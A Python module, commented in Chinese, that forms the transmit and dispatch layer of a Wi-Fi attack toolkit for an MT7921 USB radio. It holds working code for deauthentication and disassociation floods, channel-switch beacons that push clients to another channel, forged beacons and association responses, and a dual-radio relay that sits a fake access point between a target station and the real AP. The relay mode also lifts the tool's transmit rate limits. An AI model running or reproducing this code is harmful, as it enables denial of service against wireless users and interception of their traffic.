#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""l0.py — L0 驱动能力层装配（装配层，不含协议逻辑）

依据：
  * `L0 接口规格 v2` §3（发送原语）/ §4（策略钩子）/ §8（附录 A3）
  * `L0 装配集成规格` SPEC-INT-261123（R1–R10 修订全部落实）

本模块只做三件事（SPEC §3.4）：
  1. **参数归一** —— 把公开 API 的参数翻译成底层模块参数
  2. **发送调度** —— 限速、熔断、确认闸门、统计聚合、异常归一
  3. **接收分派** —— 把帧喂给 RelayLink，把待发帧按 route 路由到射频

**不实现任何协议逻辑**：帧字节由 `frames` 造，TXD 由 `tx_frame` 造，
状态机由 `relay_link` 管，帧变换由 `relay_core` 管。

分层站位（SPEC §二）：
    l0 → {frames, tx_frame, relay_link}
    relay_link → {relay_core, frames}

射频模型（SPEC R2）
-------------------
探针可能是**双射频**（A3 空中中继）。`route` 是**路由标签**，不是频段：

    命名射频   : {"a": (dev_a, "5GHz"), "b": (dev_b, "5GHz")}
    路由映射   : {"ap": "a", "sta": "b"}      # 伪 AP 用 a，STA 用 b

    单射频场景 : {"a": (dev, "5GHz")}，route 全部指向 "a"

用法（单射频，被动/攻击原语）
------------------------------
    from mmcd.radio import device
    with device.open_probe() as dev:
        device.tune(dev, "5GHz", 36)
        l0 = L0(radios={"a": (dev, "5GHz")}, confirm=True)
        l0.deauth(bssid, ra, reason=7)          # 单发
        l0.beacon("ExampleAP", bssid, 36)    # 发一个信标

用法（双射频，A3 中继）
------------------------------
    l0 = L0(radios={"a": (dev_a, "5GHz"), "b": (dev_b, "5GHz")},
            route_map={"ap": "a", "sta": "b"}, confirm=True)
    l0.relay_start(ap_bssid=FAKE, sta_bssid=REAL, sta_mac=TARGET,
                   ssid="ExampleAP", assoc_ies=target_ies)
    while True:
        l0.pump()                                # beacon 定时 + 超时 + flush
        for frame, dec in device.iter_frames(dev_a, duration_s=0.1):
            for out in l0.relay_feed(frame, "downlink" if ... else "uplink",
                                     rssi=dec.get("rssi"), fcs_err=dec.get("fcs_err", False)):
                l0.send(out)                     # out 是 TxFrame，自带 .route
    l0.relay_stop()

合规闸
------
`confirm=False`（默认）→ 一切发送被拒并返回 `(0, 0, "not-confirmed")`。
对应 CLI 的 `--acknowledge-experimental-transmit`。
"""

from __future__ import annotations

import time
import types

from ..protocol import frames
from . import relay_link, tx_frame

__all__ = [
    "L0", "L0Error",
    "ROUTE_AP", "ROUTE_STA",
    "FIF_BIT_SET", "FIF_BIT_CLR", "RFCR_DROP_UNWANTED_CTL",
]

ROUTE_AP = relay_link.ROUTE_AP       # "ap"
ROUTE_STA = relay_link.ROUTE_STA     # "sta"

# RFCR 位（与 ref/mt76-usb-macos-main/mt7921u.py 逐位一致）
FIF_BIT_SET = 1 << 0                     # MT7921_FIF_BIT_SET
FIF_BIT_CLR = 1 << 1                     # MT7921_FIF_BIT_CLR
RFCR_DROP_UNWANTED_CTL = 1 << 21         # MT_WF_RFCR_DROP_UNWANTED_CTL


class L0Error(RuntimeError):
    """L0 层可预期错误（缺射频、路由未绑、中继未启动等）。"""


def _as_band(band):
    """频段归一：接受 '5GHz'/'5g'/5 等写法，返回 '2.4GHz' 或 '5GHz'。"""
    if band in ("2.4GHz", "2.4G", "2g", "2", 2, 2.4):
        return "2.4GHz"
    if band in ("5GHz", "5G", "5g", "5", 5):
        return "5GHz"
    raise L0Error(f"未知频段: {band!r}（应为 '2.4GHz' 或 '5GHz'）")


class L0:
    """驱动能力层装配。

    Parameters
    ----------
    radios : dict[str, tuple[dev, str]]
        命名射频 → (设备句柄, 频段)。频段用于 tx_frame 的 TXD 速率选择。
    route_map : dict[str, str] | None
        路由标签 → 射频名。缺省时所有 route 指向唯一射频；
        双射频必须显式给 {"ap": ..., "sta": ...}。
    confirm : bool
        **必须显式 True 才允许发送**（对应 --acknowledge-experimental-transmit）。
    """

    def __init__(self, radios, *, route_map=None, confirm=False):
        if not radios:
            raise L0Error("radios 不能为空")
        self.radios = {}
        for name, item in radios.items():
            if not isinstance(item, (tuple, list)) or len(item) != 2:
                raise L0Error(f"radios[{name!r}] 必须是 (dev, band) 二元组")
            dev, band = item
            self.radios[name] = (dev, _as_band(band))
        # 给每张卡打统计标签，便于 tx_frame 的 per_dev 分组（SPEC §3.2）
        for name, (dev, _band) in self.radios.items():
            try:
                dev.tx_stats_key = f"radio-{name}"
            except Exception:  # noqa: BLE001 某些驱动对象禁止挂属性
                pass

        if route_map is None:
            only = next(iter(self.radios))
            route_map = {ROUTE_AP: only, ROUTE_STA: only}
        for route, radio in route_map.items():
            if radio not in self.radios:
                raise L0Error(f"route_map[{route!r}] 指向不存在的射频 {radio!r}")
        self.route_map = dict(route_map)

        self.confirm = bool(confirm)
        self._relay = None
        self._beacon = None          # 运行中的信标配置（dict）
        self._last_beacon = 0.0
        self._tx_errors = 0
        self._rx_filter_restore = None

    # ------------------------------------------------------------------
    # 射频 / 发送
    # ------------------------------------------------------------------

    def radio(self, name):
        """取 (dev, band)。"""
        try:
            return self.radios[name]
        except KeyError:
            raise L0Error(f"射频 {name!r} 不存在（已有: {list(self.radios)}）") from None

    def radio_for_route(self, route):
        try:
            return self.radios[self.route_map[route]]
        except KeyError:
            raise L0Error(f"路由 {route!r} 未绑定（route_map={self.route_map}）") from None

    def send(self, frame, radio=None, *, route=None, seq=None):
        """发送一个帧，返回 `(sent, acked, err)`。

        * `route` 给定 → 按路由表选射频（A3 中继用；`relay_feed()` 产出的是
          `TxFrame`，自带 `.route`，直接传 route=f.route 或直接 `l0.send(f)`）
        * `radio` 给定 → 指定射频名
        * 都不给 → 用第一张卡

        **异常归一**：tx_frame 的策略拒绝走异常，传输失败走返回值；
        本方法统一成 `(0, 0, err)`，并把 err 计数进 `tx_stats()`。
        """
        if route is None:
            f_route = getattr(frame, "route", None)
            if f_route is not None:
                route = f_route
        if route is not None:
            dev, band = self.radio_for_route(route)
        else:
            name = radio or next(iter(self.radios))
            dev, band = self.radio(name)
        try:
            res = tx_frame.send(dev, bytes(frame), band,
                                seq=seq, confirm=self.confirm)
        except Exception as exc:  # noqa: BLE001 策略拒绝/熔断都归一成返回值
            self._tx_errors += 1
            return (0, 0, f"{type(exc).__name__}: {exc}")
        if res[2]:
            self._tx_errors += 1
        return res

    def send_many(self, out, *, interval_s=0.0):
        """发送一批帧（逐帧 `send`，可选间隔）。返回 `[(sent, acked, err), ...]`。"""
        results = []
        for i, f in enumerate(out or ()):
            if i and interval_s:
                time.sleep(interval_s)
            results.append(self.send(f))
        return results

    def _emit(self, frame, role_route, radio):
        """按**角色默认路由**发送。

        每个原语有天然归属：beacon/deauth/auth_resp 属 AP 角色（route="ap"），
        sta_auth/sta_assoc/sta_set_pm 属 STA 角色（route="sta"）。
        单射频时两条 route 指向同一张卡，行为不变；双射频时自动落到正确的一路。

        显式传 `radio=` 则优先用命名射频（覆盖角色默认）。
        """
        if radio is not None:
            return self.send(frame, radio=radio)
        if role_route in self.route_map:
            return self.send(frame, route=role_route)
        return self.send(frame)

    # ------------------------------------------------------------------
    # 信标（§3 beacon / csa_beacon）
    # ------------------------------------------------------------------

    def beacon(self, ssid, bssid, channel, *, width=20, ies=None,
               interval_tu=100, tim_aids=(), radio=None, tsf=0, **kw):
        """构造并发送**一个**信标。持续发送请用 start_beacon()/pump()。"""
        f = frames.beacon(ssid, bssid, channel, width=width, ies=ies,
                          interval_tu=interval_tu, tim_aids=tim_aids,
                          tsf=tsf, **kw)
        return self._emit(f, ROUTE_AP, radio)

    def start_beacon(self, ssid, bssid, channel, *, width=20, ies=None,
                     interval_tu=100, radio=None, **kw):
        """启动周期信标。由 `pump()` 驱动，非线程。"""
        self._beacon = dict(ssid=ssid, bssid=bssid, channel=channel, width=width,
                            ies=ies, interval_tu=interval_tu, radio=radio, kw=kw)
        self._last_beacon = None      # None = 尚未发过，下一次 tick 立即发

    def stop_beacon(self):
        self._beacon = None
        self._last_beacon = None

    def _beacon_tick(self, now):
        """到点则发一个信标；tim_aids 取自中继引擎（增补 2：TIM/DTIM 维护）。"""
        cfg = self._beacon
        if not cfg:
            return None
        period = cfg["interval_tu"] * 1024e-6
        if self._last_beacon is not None and now - self._last_beacon < period:
            return None
        self._last_beacon = now
        tim_aids = ()
        if self._relay is not None:
            try:
                tim_aids = self._relay.tim_aids()
            except Exception:  # noqa: BLE001
                tim_aids = ()
        f = frames.beacon(cfg["ssid"], cfg["bssid"], cfg["channel"],
                          width=cfg["width"], ies=cfg["ies"],
                          interval_tu=cfg["interval_tu"], tim_aids=tim_aids,
                          **cfg["kw"])
        return self._emit(f, ROUTE_AP, cfg["radio"])

    def csa_beacon(self, bssid, ssid, new_channel, *, channel=None,
                   switch_mode=1, switch_count=1, count=16, radio=None, **kw):
        """发 CSA 信标，把客户端赶到 new_channel。

        **`channel` 强烈建议传当前信道**（frame-builders 约定 3）：
        不传则 DS 元素省略，帧不像真实信标。
        """
        out = []
        for _ in range(max(1, int(count))):
            f = frames.csa_beacon(bssid, ssid, new_channel, channel=channel,
                                  switch_mode=switch_mode,
                                  switch_count=switch_count, **kw)
            out.append(self._emit(f, ROUTE_AP, radio))
        return out

    # ------------------------------------------------------------------
    # 定向管理帧（§3）
    # ------------------------------------------------------------------

    def deauth(self, bssid, ra, reason=7, *, src_mac=None, count=1,
               interval_ms=10, pair=False, radio=None):
        """发 Deauth。`pair=True` 时发 AP→STA 与 STA→AP 各一帧为一对（GUIDE §四）。"""
        results = []
        for _ in range(max(1, int(count))):
            if pair:
                a, b = frames.deauth_pair(bssid, ra, reason)
                results.append(self._emit(a, ROUTE_AP, radio))
                results.append(self._emit(b, ROUTE_AP, radio))
            else:
                results.append(self._emit(frames.deauth(bssid, ra, reason,
                                                        src_mac=src_mac),
                                          ROUTE_AP, radio))
            if interval_ms:
                time.sleep(interval_ms / 1000.0)
        return results

    def disassoc(self, bssid, ra, reason=8, *, src_mac=None, count=1,
                 interval_ms=10, radio=None):
        results = []
        for _ in range(max(1, int(count))):
            results.append(self._emit(frames.disassoc(bssid, ra, reason,
                                                      src_mac=src_mac),
                                      ROUTE_AP, radio))
            if interval_ms:
                time.sleep(interval_ms / 1000.0)
        return results

    def auth_resp(self, bssid, ra, seq=2, status=0, *, challenge=None, radio=None):
        return self._emit(frames.auth_resp(bssid, ra, seq, status,
                                           challenge=challenge), ROUTE_AP, radio)

    def assoc_resp(self, bssid, ra, aid=1, status=0, *, ies=None,
                   band="5GHz", radio=None):
        return self._emit(frames.assoc_resp(bssid, ra, aid, status,
                                            ies=ies, band=band), ROUTE_AP, radio)

    def reassoc_resp(self, bssid, ra, aid=1, status=0, *, ies=None,
                     band="5GHz", radio=None):
        return self._emit(frames.reassoc_resp(bssid, ra, aid, status,
                                              ies=ies, band=band), ROUTE_AP, radio)

    def eapol_m1(self, bssid, ra, *, anonce=None, radio=None):
        return self._emit(frames.eapol_m1(bssid, ra, anonce=anonce), ROUTE_AP, radio)

    # ------------------------------------------------------------------
    # STA 角色（§8 附录 A3）
    # ------------------------------------------------------------------

    def sta_auth(self, bssid, ssid=None, *, src_mac=None, radio=None):
        return self._emit(frames.auth_req(bssid, ssid, src_mac=src_mac),
                          ROUTE_STA, radio)

    def sta_assoc(self, bssid, ssid, *, src_mac=None, ies=None,
                  band="5GHz", radio=None):
        return self._emit(frames.assoc_req(bssid, ssid, src_mac=src_mac,
                                           ies=ies, band=band), ROUTE_STA, radio)

    def sta_addba(self, bssid, ra, tid=0, win_size=64, *, ssn=0,
                  src_mac=None, radio=None):
        return self._emit(frames.addba_req(bssid, ra, tid, win_size, ssn=ssn,
                                           src_mac=src_mac), ROUTE_STA, radio)

    def sta_delba(self, bssid, ra, tid=0, *, reason=0, src_mac=None,
                  initiator=0, radio=None):
        """以 STA 身份回 DELBA 时 `initiator=0`（frame-builders 约定 2）。"""
        return self._emit(frames.delba(bssid, ra, tid, reason=reason,
                                       src_mac=src_mac, initiator=initiator),
                          ROUTE_STA, radio)

    def sta_deauth(self, bssid, *, src_mac=None, reason=3, radio=None):
        """以 STA 身份向 AP 发 Deauth（a2=src_mac）。"""
        return self._emit(frames.deauth(bssid, bssid, reason, src_mac=src_mac),
                          ROUTE_STA, radio)

    def sta_set_pm(self, bssid, pm=0, *, src_mac=None, tid=0, radio=None):
        """向真实 AP 上报省电状态（QoS Null 携带 PM 位）。

        GUIDE §6.1 推荐 STA 侧**常醒（pm=0）**：缓冲放在我们这里，
        避免"真实 AP 缓冲 + 我们缓冲"的两级时序对齐问题。
        """
        f = frames.qos_null(ra=bssid, ta=src_mac or bssid, da=bssid,
                            tid=tid, pm=pm, to_ds=True, from_ds=False)
        return self._emit(f, ROUTE_STA, radio)

    # ------------------------------------------------------------------
    # RX 过滤（§3 set_rxfilter）
    # ------------------------------------------------------------------

    def set_rxfilter(self, allow_ctl=True, *, radio=None):
        """放行/恢复控制帧（0xD4 ACK 等），供 P1 的 ACK 闭环计数。

        `allow_ctl=True` → 清 RFCR `DROP_UNWANTED_CTL`（ACK 进 RX）；
        退出前必须调 `restore_rxfilter()`（或直接 `set_rxfilter(False)`）。
        """
        name = radio or next(iter(self.radios))
        dev, _band = self.radio(name)
        if allow_ctl:
            dev.set_rxfilter(0, FIF_BIT_CLR, RFCR_DROP_UNWANTED_CTL)
            self._rx_filter_restore = (dev, name)
        else:
            dev.set_rxfilter(0, FIF_BIT_SET, RFCR_DROP_UNWANTED_CTL)
            self._rx_filter_restore = None

    def restore_rxfilter(self):
        """恢复 RFCR（退出路径必须调用，参照仓库 probe 的 restore 步骤）。"""
        if self._rx_filter_restore is None:
            return
        dev, _name = self._rx_filter_restore
        try:
            dev.set_rxfilter(0, FIF_BIT_SET, RFCR_DROP_UNWANTED_CTL)
        finally:
            self._rx_filter_restore = None

    # ------------------------------------------------------------------
    # 统计（§3 tx_stats）
    # ------------------------------------------------------------------

    def tx_stats(self):
        """聚合 tx_frame 的统计，并附 L0 层的错误计数。"""
        stats = tx_frame.tx_stats()
        stats.setdefault("l0", {})
        stats["l0"]["tx_errors"] = self._tx_errors
        stats["l0"]["relay_active"] = self._relay is not None
        stats["l0"]["route_map"] = dict(self.route_map)
        return stats

    # ------------------------------------------------------------------
    # 中继（§8 relay_start / relay_stats / relay_stop）
    # ------------------------------------------------------------------

    def relay_start(self, ap_bssid, sta_bssid, sta_mac, *, ssid=None,
                    assoc_ies=None, relay_filter=None, ack_policy="early",
                    addba_policy="refuse", max_retries=15,
                    downlink_buffer_max=256, forward_ap_deauth=False,
                    assoc_policy=None, max_duration_s=None, **_kw):
        """启动 A3 空中中继。

        落实 SPEC-INT：
          * **R8**：解除 tx_frame 的帧数/时长/间隔限速（保留连续错误熔断）
          * **R9**：`ssid` / `assoc_ies` 由 L1 注入（STA 侧关联必需）
          * **R2**：`tx_fn(frame, route)` 里 route ∈ {"ap","sta"}
        """
        if self._relay is not None:
            raise L0Error("中继已在运行，先 relay_stop()")
        # 先构造（校验参数，失败则**不留下任何限速副作用**）
        link = relay_link.RelayLink(
            tx_fn=lambda f, route: self.send(f, route=route),
            ap_bssid=ap_bssid, sta_bssid=sta_bssid, sta_mac=sta_mac,
            ssid=ssid, assoc_ies=assoc_ies,
            relay_filter=relay_filter, ack_policy=ack_policy,
            addba_policy=addba_policy, max_retries=max_retries,
            downlink_buffer_max=downlink_buffer_max,
            forward_ap_deauth=forward_ap_deauth,
            assoc_policy=assoc_policy, max_duration_s=max_duration_s, **_kw)
        # R8：中继是用户流量转发，不是攻击原语 —— 解除三重限速，保留熔断
        tx_frame.set_tx_limits(min_interval_s=0, max_frames=None,
                               max_duration_s=None, enforce=True)
        try:
            link.start()
        except Exception:
            tx_frame.set_tx_limits()      # 启动失败 → 恢复缺省，不留副作用
            raise
        self._relay = link
        return link

    def relay_feed(self, frame, direction, *, rssi=None, fcs_err=False):
        """把一帧喂给中继，返回待发帧列表（`TxFrame`，自带 `.route`）。"""
        if self._relay is None:
            raise L0Error("中继未启动")
        return self._relay.feed(frame, direction, rssi=rssi, fcs_err=fcs_err)

    def relay_ps_poll(self, frame):
        if self._relay is None:
            raise L0Error("中继未启动")
        return self._relay.on_ps_poll(frame)

    def relay_stats(self):
        if self._relay is None:
            return {}
        return self._relay.stats()

    def relay_stop(self):
        """停中继并**恢复 tx_frame 的缺省限速**（R8）。"""
        if self._relay is not None:
            try:
                self._relay.stop()
            finally:
                self._relay = None
        tx_frame.set_tx_limits()   # 恢复缺省

    # ------------------------------------------------------------------
    # 主循环助手
    # ------------------------------------------------------------------

    def pump(self, now=None):
        """主循环的一次心跳：信标定时 + 中继超时/重传 + 待发帧。

        返回本次发出的 `(sent, acked, err)` 结果列表。
        调用方负责把 `iter_frames()` 收到的帧喂给 `relay_feed()`。
        """
        now = time.monotonic() if now is None else now
        out = []
        r = self._beacon_tick(now)
        if r is not None:
            out.append(r)
        if self._relay is not None:
            for f in self._relay.on_timeout(now) or ():
                out.append(self.send(f))
        return out

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        try:
            self.relay_stop()
        finally:
            self.restore_rxfilter()
        return False

    def __repr__(self):  # pragma: no cover - 调试
        return (f"<L0 radios={list(self.radios)} routes={self.route_map} "
                f"confirm={self.confirm} relay={'on' if self._relay else 'off'}>")
